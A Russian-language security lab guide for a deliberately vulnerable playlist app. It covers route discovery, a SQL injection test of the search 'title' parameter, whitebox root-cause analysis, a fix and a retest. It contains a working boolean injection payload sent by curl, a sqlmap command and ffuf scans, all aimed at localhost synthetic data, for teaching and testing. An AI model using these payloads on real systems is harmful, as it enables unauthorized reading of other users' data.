# LAB-08 — SQL-инъекция в поиске плейлистов (CWE-89)

Blackbox сначала устанавливает доступные поисковые workflow и параметры через UI, HTTP history и ограниченный content discovery. Адреса лабораторного и контрольного обработчиков приводятся только после discovery.

## 1. Цель

Проверить, влияет ли пользовательский параметр поиска на структуру SQL-запроса, позволяет ли обойти фильтрацию по профилю и подтвердить разницу между уязвимой raw SQL реализацией и ORM вариантом.

## 2. Подготовка

**Общая настройка PostgreSQL fixtures и reader session:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md), разделы 1–4.

Используйте `lab_dast_owner` и `lab_dast_reader` и две приватные записи, которые создаёт bootstrap из KALI-QUICKSTART. В этой LAB нужен именно PostgreSQL 17. Версию СУБД проверяйте **на хосте, в PowerShell**, а не в терминале Kali: `docker compose -f compose.yaml -f compose.vulnerable.yaml exec db psql -U vktospotify -d vktospotify -c 'SELECT version();'`. Не используйте реальные данные.

## 3. Blackbox — разведка SQL-поиска из Kali Linux

### 3.0 Самостоятельное обнаружение HTTP-маршрута до проверки уязвимости

На этом этапе endpoint ещё неизвестен. Не копируйте путь из разделов эксплуатации и не отправляйте запросы на предполагаемый маршрут. Сначала соберите фактическую поверхность приложения: HTML-ссылки, form actions, подключённые ресурсы и результаты ограниченного content discovery. Весь поиск ниже ограничен локальным vulnerable overlay на TCP 8001.

```bash
curl -sS -D lab-recon-root.headers -o lab-recon-root.html http://127.0.0.1:8001/
head -n 1 lab-recon-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab-recon-root.html | sort -u
curl -sS -D lab-recon-robots.headers -o lab-recon-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab-recon-sitemap.headers -o lab-recon-sitemap.xml http://127.0.0.1:8001/sitemap.xml
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab-route-prefixes.txt
printf '%s\n' 'admin' 'redirect' 'csrf' 'idor' 'rce' 'cve' 'sqli' 'upload' > lab-route-groups.txt
printf '%s\n' 'change-state' 'playlists' 'evaluate' 'nltk-model' 'requests-redirect' 'mime' 'django-truncatechars-html' > lab-route-actions.txt
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-two-level.json
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -w lab-route-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-three-level.json
jq -r '.results[] | [.status, .url, .length] | @tsv' lab-recon-two-level.json lab-recon-three-level.json | sort -u
```

Сопоставьте найденные пути с назначением этой LAB по названию ресурса, форме, параметрам и HTTP-методу. Для каждой кандидатной страницы/формы выполните обычный пользовательский workflow в браузере Kali и подтвердите запрос в DevTools → Network; CLI-альтернатива — повторить только уже обнаруженный безопасный GET через `curl -i`. Если маршрут не появился в HTML, robots/sitemap, опубликованной API-схеме или результатах ffuf, это означает, что Blackbox discovery пока не установил его адрес: не подменяйте этот результат заранее известным URL. Зафиксируйте источник каждого обнаружения и только после подтверждения переходите к профильной проверке. Для закрытых/непубликуемых лабораторных маршрутов отдельно отметьте ограничение Blackbox и подтвердите фактическую регистрацию маршрута на Whitebox-этапе через Django URL resolver.

Разведка начинается с реального пользовательского workflow поиска, а не с повторного общего сканирования.

### Порядок первичной разведки

Сначала подтвердите scope и выполните общие fingerprint-команды из KALI-QUICKSTART.md, разделы 1–2. Затем откройте приложение в браузере Kali и просмотрите DevTools → Network (включите Preserve log). Изучите переходы, формы, API-вызовы и статические ресурсы; Burp Proxy — необязательная альтернатива DevTools.

Воспроизводимый CLI workflow приведён в Приложении A.1–A.2: `GET /library/`, `GET /api/v1/openapi.json`, затем три запроса к `/_lab/sqli/playlists/` и `/_lab/reference/sqli/playlists/` с фиксированным параметром `title`. Сохраните baseline, boolean payload и ORM control. Сравните JSON и synthetic playlist titles; HTTP status без проверки содержимого не является подтверждением SQLi.

Если применяется ZAP, ограничьте Context только локальным стендом; начните со Spider и Passive Scan. Active Scan используйте только для явно разрешённых маршрутов лаборатории. Вывод команд остаётся в терминале; автоматически создавать каталоги и текстовые дампы не требуется.

### 3.1 Обнаружение поискового workflow

Общие scope и fingerprint уже описаны в KALI-QUICKSTART.md. Если Kali работает в отдельной VM, используйте подтверждённый host-only IPv4 хоста; не сканируйте публичный адрес, WAN или tunnel. Для CLI-инвентаризации откройте страницу библиотеки и OpenAPI, затем выведите только документированные search paths:

```bash
curl -sS -i "http://127.0.0.1:8001/library/"
curl -sS "http://127.0.0.1:8001/" | grep -Eo '(href|action)="[^"]+"' | sort -u
curl -sS "http://127.0.0.1:8001/api/v1/openapi.json" | jq -r '.paths | keys[] | select(test("search"; "i"))'
```

Затем откройте интерфейс библиотеки, выполните штатный поиск и найдите соответствующий GET-запрос в DevTools → Network. OpenAPI и HTML дают кандидатов; фактический запрос и имя параметра фиксируйте только по реальному workflow. Зафиксируйте фактическое имя параметра, кодирование, роль, baseline response и синтетические записи, видимые тестовому пользователю. Burp Repeater остаётся необязательной альтернативой для replay.

### 3.2 Обнаружение поиска через реальный workflow

1. Откройте приложение в обычном браузере Kali и просмотрите DevTools → Network; Burp Proxy — необязательная альтернатива. Для проверки доступности интерфейса и сохранения baseline выполните:

   ```bash
   curl -sS -D lab08-library.headers -o lab08-library.html http://127.0.0.1:8001/library/
   head -n 1 lab08-library.headers
   ```

2. Используйте созданные Quickstart аккаунты: lab_dast_reader — проверяющая сторона, lab_dast_owner — владелец приватного плейлиста. Не смешивайте cookie-сессии. Проверьте, что оба cookie jar созданы и доступны только текущему пользователю:

   ```bash
   test -r reader.cookies && test -r owner.cookies
   stat -c '%a %n' reader.cookies owner.cookies
   ```

3. Войдите как lab_dast_reader, откройте библиотеку и выполните обычный поиск по уникальному тестовому названию. Для CLI baseline используйте фиксированный reader marker:

   ```bash
   curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
   ```

4. В DevTools → Network найдите запрос, который появился именно после отправки формы поиска. Зафиксируйте method, path, query/body, Content-Type, CSRF, роль и ответ. Команда ниже сохраняет эквивалентный штатный запрос после подтверждения фактического маршрута и параметра:

   ```bash
   curl -sS -D lab08-reader-baseline.headers -o lab08-reader-baseline.json -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
   head -n 1 lab08-reader-baseline.headers
   sha256sum lab08-reader-baseline.headers lab08-reader-baseline.json
   ```

5. Проверить пустую строку как negative input (текущий обработчик ожидаемо возвращает HTTP 400), затем выполнить baseline-поиск по обычному названию и по названию с пробелами. Для SQLi baseline используйте фиксированную запись LAB DAST reader private playlist из bootstrap:

   ```bash
   curl -sS -i -b reader.cookies --get --data-urlencode 'title=' http://127.0.0.1:8001/_lab/sqli/playlists/
   curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
   curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader playlist with spaces' http://127.0.0.1:8001/_lab/sqli/playlists/
   ```

6. Войдите как lab_dast_owner и убедитесь, что bootstrap создал в его профиле приватную запись LAB DAST owner private playlist. Используйте именно эту запись:

   ```bash
   curl -sS -i -b owner.cookies --get --data-urlencode 'title=LAB DAST owner private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
   ```

7. Убедитесь, что обычный поиск lab_dast_reader не возвращает приватный маркер lab_dast_owner:

   ```bash
   grep -F 'LAB DAST owner private playlist' lab08-reader-baseline.json || printf '%s\n' 'PASS: owner marker absent from reader baseline'
   ```

8. Не используйте URL из Whitebox-карты до обнаружения соответствующего запроса через интерфейс и DevTools Network. Подтверждение маршрута должно предшествовать replay; для проверки используйте только фиксированные синтетические записи.

### 3.3 Ручная проверка параметра через curl (Burp Repeater — необязательная альтернатива)

1. Выполнить штатный запрос от имени lab_dast_reader и проверить, что ответ совпадает с baseline:

   ```bash
   curl -sS -D lab08-baseline.headers -o lab08-baseline.json -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
   ```

2. Изменить только значение обнаруженного параметра поиска, сохранив метод, cookies, CSRF и остальные поля. Для текущего fixture меняется только title:

   ```bash
   curl -sS -D lab08-quote.headers -o lab08-quote.json -b reader.cookies --get --data-urlencode "title='" http://127.0.0.1:8001/_lab/sqli/playlists/
   ```

3. Сначала проверить одиночную кавычку и сравнить status, JSON shape, response length и сообщения об ошибке:

   ```bash
   head -n 1 lab08-quote.headers
   jq -S 'keys' lab08-quote.json
   wc -c lab08-baseline.json lab08-quote.json
   ```

   Ошибка SQL сама по себе не подтверждает межпрофильное чтение. Не включайте traceback или SQL credentials в отчёт.

4. Проверить ограниченный логический ввод, предназначенный для чтения в изолированной лаборатории. Не применять stacked queries, UPDATE/DELETE, чтение системных таблиц, dump или извлечение секретов:

   ```bash
   curl -sS -D lab08-boolean.headers -o lab08-boolean.json -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/sqli/playlists/
   head -n 1 lab08-boolean.headers
   ```

5. Сравнить ответ lab_dast_reader с контрольным запросом и приватной записью lab_dast_owner. Положительное доказательство — запрос reader возвращает уникальную запись owner, отсутствовавшую в исходном baseline:

   ```bash
   grep -F 'LAB DAST owner private playlist' lab08-boolean.json
   grep -F 'LAB DAST reader private playlist' lab08-baseline.json
   sha256sum lab08-baseline.json lab08-boolean.json
   ```

6. Если ответ изменился только по статусу или длине, но чужая синтетическая запись не раскрыта, SQLi с межпрофильным влиянием не подтверждена. Зафиксировать отрицательный результат без преувеличения:

   ```bash
   if grep -Fq 'LAB DAST owner private playlist' lab08-boolean.json; then
     echo 'CONFIRMED: owner marker disclosed to reader'
   else
     echo 'NOT CONFIRMED: owner marker absent from reader response'
   fi
   ```

### 3.4 Повторяемая контрольная серия

После обнаружения фактического маршрута и параметра можно выполнить эквивалентные запросы через curl. Ниже путь и параметр — контрольные ориентиры для текущего LAB; в реальном прогоне сначала подтвердите их через DevTools Network. Для команд используйте отдельный `reader.cookies` из Quickstart. Не помещайте пароли, cookies или CSRF-токены в историю shell и не сохраняйте cookie jar в Git.

- Baseline: штатный поисковый запрос от имени `lab_dast_reader`.
- Контроль: запрос `lab_dast_reader` с уникальным обычным названием.
- Тест: тот же запрос с ограниченным логическим значением.
- Контроль владения: войти как `lab_dast_owner` и проверить, что контрольная запись действительно принадлежит его профилю.
- Retest: повторить исходную серию на защищённой реализации; `lab_dast_reader` не должен получать приватную запись `lab_dast_owner`.

Результаты `curl` выводятся прямо в терминал. HTTP request/response смотрите в DevTools → Network; для повторения используйте `curl` из Приложения A. Burp Repeater — необязательная альтернатива. Автоматически создавать evidence-каталоги или TXT не требуется.

### Командный сценарий: разведка поискового workflow

```bash
curl -sS -i http://127.0.0.1:8001/library/
curl -sS -i http://127.0.0.1:8001/api/v1/openapi.json
curl -sS http://127.0.0.1:8001/library/ | grep -Ein '<form|search|title|query'
```

**Пояснение каждой команды:**

- `curl -sS -i http://127.0.0.1:8001/library/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/library/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS -i http://127.0.0.1:8001/api/v1/openapi.json` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/api/v1/openapi.json`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS http://127.0.0.1:8001/library/ | grep -Ein '<form|search|title|query'` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/library/`. `-sS` скрывает progress meter и показывает ошибки.


Учебный обработчик принимает параметр `title`. Следующие команды проверяют его напрямую, без переменных и интерактивных prompts.



### Командный сценарий: baseline, boolean probe и ORM negative control

```bash
curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
curl -sS -D lab08-sqli.headers -o lab08-sqli.json -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/sqli/playlists/
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/reference/sqli/playlists/
```

**Пояснение каждой команды:**

- `curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/sqli/playlists/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `--data-urlencode` кодирует поля формы/query; `--get` помещает параметры в query string.
- `curl -sS -D lab08-sqli.headers -o lab08-sqli.json -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/sqli/playlists/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/sqli/playlists/`. `-sS` скрывает progress meter и показывает ошибки; `-D` сохраняет headers; `-o` сохраняет body; `-b` отправляет cookies из jar; `--data-urlencode` кодирует поля формы/query; `--get` помещает параметры в query string.
- `curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/reference/sqli/playlists/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/reference/sqli/playlists/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `--data-urlencode` кодирует поля формы/query; `--get` помещает параметры в query string.


Первый запрос — baseline reader. Второй должен раскрыть synthetic owner и reader playlists из-за SQL concatenation. Третий передаёт тот же ввод в ORM reference и должен вернуть ноль совпадений. Сравнивайте JSON и synthetic titles, не только HTTP status.



### Командный сценарий: ограниченная проверка sqlmap

```bash
sqlmap -u 'http://127.0.0.1:8001/_lab/sqli/playlists/?title=LAB' --load-cookies=reader.cookies -p title --risk=1 --level=1 --threads=1 --technique=BE --batch --flush-session
```

**Пояснение каждой команды:**

- `sqlmap -u 'http://127.0.0.1:8001/_lab/sqli/playlists/?title=LAB' --load-cookies=reader.cookies -p title --risk=1 --level=1 --threads=1 --technique=BE --batch --flush-session` — `sqlmap` тестирует только `title`; `-p` ограничивает параметр, `--risk=1 --level=1` задают минимальную интенсивность, `--threads=1` отключает параллельность, `--technique=BE` выбирает Boolean/Error-based техники, `--batch` отключает prompts.


`--load-cookies` читает Netscape cookie jar, созданный Quickstart; `-p title` ограничивает тест одним параметром; `--risk=1 --level=1` оставляют минимальные настройки; `--threads=1` исключает параллелизм; `--technique=BE` ограничивает boolean-based/error-based техники. Не используйте `--dump`, stacked queries или системные таблицы.

### 3.5 Эксплуатация уязвимости в Blackbox

Выполните boolean-based контроль на синтетических плейлистах от имени reader. Payload меняет условие SQL, но не содержит UPDATE/DELETE/INSERT и не меняет записи.

```bash
curl -sS -D lab08-exploit.headers -o lab08-exploit.json -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/sqli/playlists/
head -n 1 lab08-exploit.headers
grep -F 'LAB DAST owner private playlist' lab08-exploit.json
grep -F 'LAB DAST reader private playlist' lab08-exploit.json
```

Появление в одном ответе приватных записей owner и reader подтверждает обход фильтрации по profile_id через SQL injection. Ограничьте проверку локальными synthetic fixtures; не используйте дамп, перечисление схемы или извлечение реальных данных.


## 4. Whitebox — первопричина

Выполните поиск SQL sink и безопасного ORM reference в PowerShell на хосте из корня checkout:

```powershell
rg -n "insecure_playlist_search_sql|cursor.execute|LibraryPlaylist.objects.filter|secure_playlist_search_reference|title" transfer config
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "from django.db import connection; print('DB_VENDOR=', connection.vendor)"
```

**Пояснение каждой команды:**

- `rg -n "insecure_playlist_search_sql|cursor.execute|LibraryPlaylist.objects.filter|secure_playlist_search_reference|title" transfer config` — `rg` ищет вызов/функцию в исходниках и показывает файл/строку.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "from django.db import connection; print('DB_VENDOR=', connection.vendor)"` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.


rg -n показывает путь и номер строки; сопоставьте пользовательский параметр с формированием SQL и ORM control. Команда Django печатает только backend name, не подключение и не credentials.

1. Проследить маршрут /_lab/sqli/playlists/ до insecure_playlist_search_sql:

   ```bash
   rg -n -C 4 'sqli/playlists|insecure_playlist_search_sql' config/vulnerable_urls.py transfer
   ```

2. Проверить, строится ли SQL строковой интерполяцией/f-string. Откройте контекст функции:

   ```bash
   rg -n -A 60 'def insecure_playlist_search_sql' transfer/vulnerable_views.py
   ```

3. Установить, где должен применяться профильный фильтр и как параметр пользователя попадает в SQL:

   ```bash
   rg -n -C 5 'insecure_playlist_search_sql|request\.GET|request\.POST|cursor\.execute|execute\(' transfer/vulnerable_views.py
   ```

4. Сравнить с secure_playlist_search_reference, который использует Django ORM и фильтр профиля:

   ```bash
   rg -n -A 55 'def secure_playlist_search_reference' transfer/vulnerable_views.py
   rg -n -C 4 'secure_playlist_search_reference|library_profile' transfer
   ```

5. Проверить, какой DB backend и SQL dialect реально используется; не переносить поведение PostgreSQL на SQLite без проверки:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.db import connection; print('DB_VENDOR=', connection.vendor); print('DB_ENGINE=', connection.settings_dict['ENGINE'])"
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import psycopg; print('PSYCOPG_VERSION=', psycopg.__version__)"
   ```

   Сверьте backend с тем, на котором выполняется ручной тест и CI.

## 5. Оценка риска

- **CWE-89:** Improper Neutralization of Special Elements used in an SQL Command.
- Предусловие: доступ к endpoint и возможность контролировать параметр поиска.
- Подтверждённое влияние: чтение записей вне профиля, если это наблюдалось в ответе.
- Не заявлять UPDATE/DELETE, stacked queries или чтение произвольных таблиц, если они не проверялись.
- Отдельно указать роль и ограничения длины/фильтрации.

## 6. Рекомендации по устранению уязвимости и ретест

Использовать ORM или параметризованные запросы; сохранять фильтрацию по владельцу на сервере; не конкатенировать пользовательский ввод в SQL. Повторить обычный запрос и payload на обоих маршрутах. Уязвимый маршрут после исправления должен быть удалён/переведён на безопасную реализацию; чужие записи не должны появляться.

### Командный сценарий: Whitebox, regression и retest

```powershell
rg -n "SELECT id, title, provider|WHERE profile_id|secure_playlist_search_reference" transfer
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabSqlInjectionTests
curl.exe -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8000/_lab/sqli/playlists/
```

**Пояснение каждой команды:**

- `rg -n "SELECT id, title, provider|WHERE profile_id|secure_playlist_search_reference" transfer` — `rg` ищет вызов/функцию в исходниках и показывает файл/строку.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabSqlInjectionTests` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере; `manage.py test` запускает названный regression test.
- `curl.exe -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8000/_lab/sqli/playlists/` — Отправляет HTTP-запрос на `http://127.0.0.1:8000/_lab/sqli/playlists/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `--data-urlencode` кодирует поля формы/query; `--get` помещает параметры в query string.


Тест на broken подтверждает уязвимый fixture, а HTTP 404 на 8000 — только изоляцию учебного endpoint. После исправления параметризованный запрос должен возвращать только записи текущего профиля; ORM control должен продолжать работать.


## 7. Проверка и фиксация результата из Kali

Все Blackbox-запросы, разведка и эксплуатационная проверка выполняются из Kali. Проверка Django test suite в CI/на машине сборки — отдельная регрессионная проверка и не заменяет HTTP-тест с Kali.

1. Повторить штатный запрос поиска от имени lab_dast_reader и подтвердить, что он возвращает только записи его профиля:

   ```bash
   curl -sS -D lab08-retest-reader.headers -o lab08-retest-reader.json -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
   grep -F 'LAB DAST reader private playlist' lab08-retest-reader.json
   if grep -Fq 'LAB DAST owner private playlist' lab08-retest-reader.json; then echo 'FAIL: owner record visible'; else echo 'PASS: owner record absent'; fi
   ```

2. Повторить тот же обнаруженный запрос с контрольным значением, содержащим кавычку/логический оператор:

   ```bash
   curl -sS -D lab08-retest-probe.headers -o lab08-retest-probe.json -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/sqli/playlists/
   head -n 1 lab08-retest-probe.headers
   ```

3. Сравнить vulnerable и ORM reference ответы:

   ```bash
   curl -sS -D lab08-retest-reference.headers -o lab08-retest-reference.json -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/reference/sqli/playlists/
   diff -u <(jq -S . lab08-retest-probe.json) <(jq -S . lab08-retest-reference.json) || true
   ```

4. Зафиксировать версии Kali-инструментов и PostgreSQL. Версию PostgreSQL получить на машине-хосте из контейнера; не раскрывать DB credentials:

   ```bash
   nmap --version | head -n 2
   curl --version | head -n 1
   if command -v burpsuite >/dev/null 2>&1; then dpkg-query -W burpsuite; else printf 'Burp Suite не установлен (необязательный инструмент)\n'; fi
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec db psql -U playlist -d playlist -Atc 'SHOW server_version;'
   ```

   Если фактические имя БД/пользователя отличаются, используйте значения Compose без вывода пароля. Команда psql запрашивает только server_version.

5. Сохранить только обезличенные HTTP-запросы/ответы, synthetic IDs и результат. Удалить cookies, CSRF, пароли и реальные данные из копий для отчёта:

   ```bash
   sed -E 's/^(Cookie|Set-Cookie|Authorization|X-CSRFToken):.*/\1: <REDACTED>/I' lab08-retest-reader.headers > lab08-retest-reader.headers.redacted
   sha256sum lab08-retest-reader.headers.redacted lab08-retest-reader.json lab08-retest-probe.headers lab08-retest-probe.json
   ```

6. Регрессионный pytest запускается в CI на PostgreSQL 17; локальная проверка SQLi не должна переключать БД на SQLite. Результат CI фиксируется по commit SHA и URL workflow run:

   ```bash
   gh run list --repo pohib/playlist-bridge --branch broken --commit "$(git rev-parse HEAD)" --limit 1
   gh run view --repo pohib/playlist-bridge --log
   ```

   Убедитесь, что head SHA запуска совпадает с текущим commit; не переносите результат старого workflow.

## 8. Материалы для отчётной документации

Сохранить два аккаунта, seed data, baseline response, encoded payload, response с чужой записью, reference response, SQL call chain, diff исправления и ретест.

> На Blackbox-этапе параметр [имя] был проверен на изменение логики запроса. Под payload [значение] endpoint вернул [фактический результат], включая [чужую запись/отсутствие эффекта]. Whitebox-анализ показал [конкатенация SQL/параметризация]. После исправления [результат].

## полный паспорт тест-кейса

### Сбор данных и заполнение паспорта по фактическому прогону

На Docker-хосте из корня checkout выполните:

```powershell
git branch --show-current
git rev-parse HEAD
Get-Date -Format o
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

`git branch --show-current` фиксирует ветку (ожидается `broken`); `git rev-parse HEAD` даёт commit SHA для поля «Объект / версия»; `Get-Date -Format o` фиксирует дату/часовой пояс; `docker compose ... ps` подтверждает состояние сервисов. В Kali из каталога с доказательствами выполните:

```bash
sha256sum lab08-sqli.headers lab08-sqli.json
```

`sha256sum` вычисляет хэш каждого сохранённого HTTP-артефакта. В паспорт перенесите точные URL/методы из команд, ожидаемый результат — из критерия этого LAB, фактический — только из полученных ответов, а статус «подтверждено» ставьте лишь после положительного и отрицательного контроля. В «Доказательства» укажите имена файлов, SHA-256 и timestamp; cookie jars, пароли и секреты не прикладывайте. CVSS не выводите автоматически из CWE/CVE: до оценки фактического воздействия используйте NOT_SCORED.



| Поле | Заполняемые сведения |
|---|---|
| ID / название | LAB-08 — SQL-инъекция в поиске плейлистов |
| Объект / версия | Playlist Bridge, broken, PostgreSQL [версия], commit [SHA] |
| Методика | Blackbox → Whitebox → remediation → retest |
| Точка входа / метод | GET /_lab/sqli/playlists/; параметр title; контрольный ORM endpoint |
| CWE / CVE | CWE-89 / CVE отсутствует |
| OWASP WSTG | WSTG v4.2: WSTG-INPV-05 — SQL Injection. |
| MITRE ATT&CK | Не назначается автоматически: локальный PoC и CWE/CVE сами по себе не доказывают конкретную технику ATT&CK; указывать технику только при совпадении с фактически наблюдавшимся поведением. |
| CVSS | NOT_SCORED — требуется ручной прогон с двумя ролями и проверка фактического объёма доступных чужих данных; CWE-89 сам по себе не определяет score. |
| Актив / CIA | Таблица LibraryPlaylist, профили и приватные плейлисты |
| Предусловия / роль | `lab_dast_reader` — авторизованный проверяющий пользователь; `lab_dast_owner` — владелец приватной записи; отдельные cookie jars |
| Инструменты и версии | [curl, sqlmap, psql/Docker, PostgreSQL и версии; Burp — только если использовался] |
| Разведка | [поиск в интерфейсе, baseline title, обработка кавычек и спецсимволов] |
| Гипотеза | [параметр влияет на структуру SQL и обходит профильный фильтр] |
| Шаги | [обычный запрос, тестовый payload, сравнение ответов vulnerable и ORM] |
| Контрольный сценарий | [обычный поиск показывает только собственные записи] |
| Ожидаемый результат | [тестовый payload возвращает чужую синтетическую запись только на vulnerable route] |
| Фактический результат | [HTTP status, result_count, UUID/название чужой записи] |
| Доказательства | [два аккаунта, seed data, request/response, DB backend/version, timestamp] |
| Статус | [подтверждено / не подтверждено] |
| Whitebox-причина | [raw SQL concatenation, параметры и отсутствие безопасной параметризации] |
| Влияние CIA | [подтверждённое чтение данных вне профиля; не приписывать UPDATE/DELETE] |
| Границы | [только проверенные SELECT-пути; dialect PostgreSQL; stacked queries не заявлять] |
| Риск | [вероятность, влияние, методика и обоснование] |
| Исправление | ORM или параметризованный SQL + серверная фильтрация профиля |
| Retest | [тот же payload больше не возвращает чужие записи; легитимный поиск работает] |
| Регрессия | [поиск собственных плейлистов и другие DB операции] |
| Итог | [фактический вывод] |

**Шаблон описания результата:** «В LAB-08 параметр поиска [имя] проверен на возможность изменения логики SQL. При вводе [payload] сервер вернул [фактический результат], включая [чужую запись/отсутствие эффекта]. Whitebox выявил [конкатенация/параметризация]. Результат классифицирован как CWE-89. После перехода на [ORM/параметризацию] повторный тест показал [результат]».

**Приложения:** E-01 описание тестовых профилей; E-02 baseline; E-03 injection request/response; E-04 SQL call chain; E-05 diff и retest; E-06 тестовый вывод и версия PostgreSQL. Указать SHA-256 и назначение каждого артефакта.

## Очистка локальных evidence-файлов

После фиксации результатов удалите локальные запросы/ответы и discovery wordlists. Общие `reader.cookies` и `owner.cookies` не удаляйте: они используются другими сценариями:

```bash
rm -f lab-recon-root.headers lab-recon-root.html lab-recon-robots.headers lab-recon-robots.txt lab-recon-sitemap.headers lab-recon-sitemap.xml lab-recon-two-level.json lab-recon-three-level.json lab-route-prefixes.txt lab-route-groups.txt lab-route-actions.txt lab08-library.headers lab08-library.html lab08-reader-baseline.headers lab08-reader-baseline.json lab08-baseline.headers lab08-baseline.json lab08-quote.headers lab08-quote.json lab08-boolean.headers lab08-boolean.json lab08-sqli.headers lab08-sqli.json lab08-exploit.headers lab08-exploit.json lab08-retest-reader.headers lab08-retest-reader.json lab08-retest-probe.headers lab08-retest-probe.json lab08-retest-reference.headers lab08-retest-reference.json
```
